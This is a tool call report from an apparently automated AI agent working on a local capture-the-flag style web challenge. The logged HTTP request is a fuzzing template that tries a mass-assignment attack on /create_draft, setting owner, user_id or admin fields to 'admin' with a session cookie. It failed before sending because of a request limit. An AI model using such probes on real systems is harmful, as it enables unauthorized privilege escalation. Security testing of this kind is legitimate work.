# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3N5SjmCN5tebbWbJzSNKQEGJHsF
- **Identifier**: owner_injection_probe_retry

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
https: auto
keyword: 127.0.0.1:5003
max-body-size: 4096
max-requests: 12
method: GET
packet: "POST /create_draft HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nCookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_2aU7w87yjB-.axTwYw.2VfkHzjeYMYaNU6dw1Ss4_Gc-JA\r\nContent-Length: {{int(0|0)}}\r\n\r\ntitle=owner-probe-{{list(owner|user|user_id|_user_id|author|admin)}}&content=probe&submit=Save+Draft&{{list(owner|user|user_id|_user_id|author|admin)}}=admin"
query: {}
redirect-times: 0
runtime_id: a1f3f976-2a74-4f97-a6b3-679992fdf3f4
save-packet: true
timeout: 10
variables: {}
``````````

## Execution Result Preview

``````````
OBSERVATIONS:
exec yakc with code failed: Panic Stack:
__yak_main__
514 |     if fuzztag {
 515 |         packets, renderErr = fuzz.RenderHTTPTemplate(packet, variables, maxRequests, requestCtx)
 516 |         if renderErr != nil {
 517 >             die(formatFuzzTagRenderFailure(renderErr))
                      ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
 518 |         }
 519 |     }
 520 |     for _, renderedPacket := range packets {

YakVM Panic: FuzzTag render failed before sending: template expansion exceeds request limit 12. max-requests=12; no request was sent. Recovery: reduce the FuzzTag combinations or increase max-requests (allowed range 1..500), then retry.[error] exec yakc with code failed: Panic Stack:
__yak_main__
514 |     if fuzztag {
 515 |         packets, renderErr = fuzz.RenderHTTPTemplate(packet, variables, maxRequests, requestCtx)
 516 |         if renderErr != nil {
 517 >             die(formatFuzzTagRenderFailure(renderErr))
                      ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
 518 |         }
 519 |     }
 520 |     for _, renderedPacket := range packets {

YakVM Panic: FuzzTag render failed before sending: template expansion exceeds request limit 12. max-requests=12; no request was sent. Recovery: reduce the FuzzTag combinations or increase max-requests (allowed range 1..500), then retry.


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-131651_pid1459893/aispace/1521_session_20261214_90254/task_plan-task766ba4a1-7489-4004-9ffa-d4809fb7eb27_flag_获取admin_凭据受控验证与信息面复核/tool_calls/3_do_http_request_owner_injection_probe_retry/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-131651_pid1459893/aispace/1521_session_20261214_90254/task_plan-task766ba4a1-7489-4004-9ffa-d4809fb7eb27_flag_获取admin_凭据受控验证与信息面复核/tool_calls/3_do_http_request_owner_injection_probe_retry/result.txt
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-131651_pid1459893/aispace/1521_session_20261214_90254/task_plan-task766ba4a1-7489-4004-9ffa-d4809fb7eb27_flag_获取admin_凭据受控验证与信息面复核/tool_calls/3_do_http_request_owner_injection_probe_retry/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-131651_pid1459893/aispace/1521_session_20261214_90254/task_plan-task766ba4a1-7489-4004-9ffa-d4809fb7eb27_flag_获取admin_凭据受控验证与信息面复核/tool_calls/3_do_http_request_owner_injection_probe_retry/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-131651_pid1459893/aispace/1521_session_20261214_90254/task_plan-task766ba4a1-7489-4004-9ffa-d4809fb7eb27_flag_获取admin_凭据受控验证与信息面复核/tool_calls/3_do_http_request_owner_injection_probe_retry/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-131651_pid1459893/aispace/1521_session_20261214_90254/task_plan-task766ba4a1-7489-4004-9ffa-d4809fb7eb27_flag_获取admin_凭据受控验证与信息面复核/tool_calls/3_do_http_request_owner_injection_probe_retry/result.txt)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-131651_pid1459893/aispace/1521_session_20261214_90254/task_plan-task766ba4a1-7489-4004-9ffa-d4809fb7eb27_flag_获取admin_凭据受控验证与信息面复核/tool_calls/3_do_http_request_owner_injection_probe_retry/manifest.json)
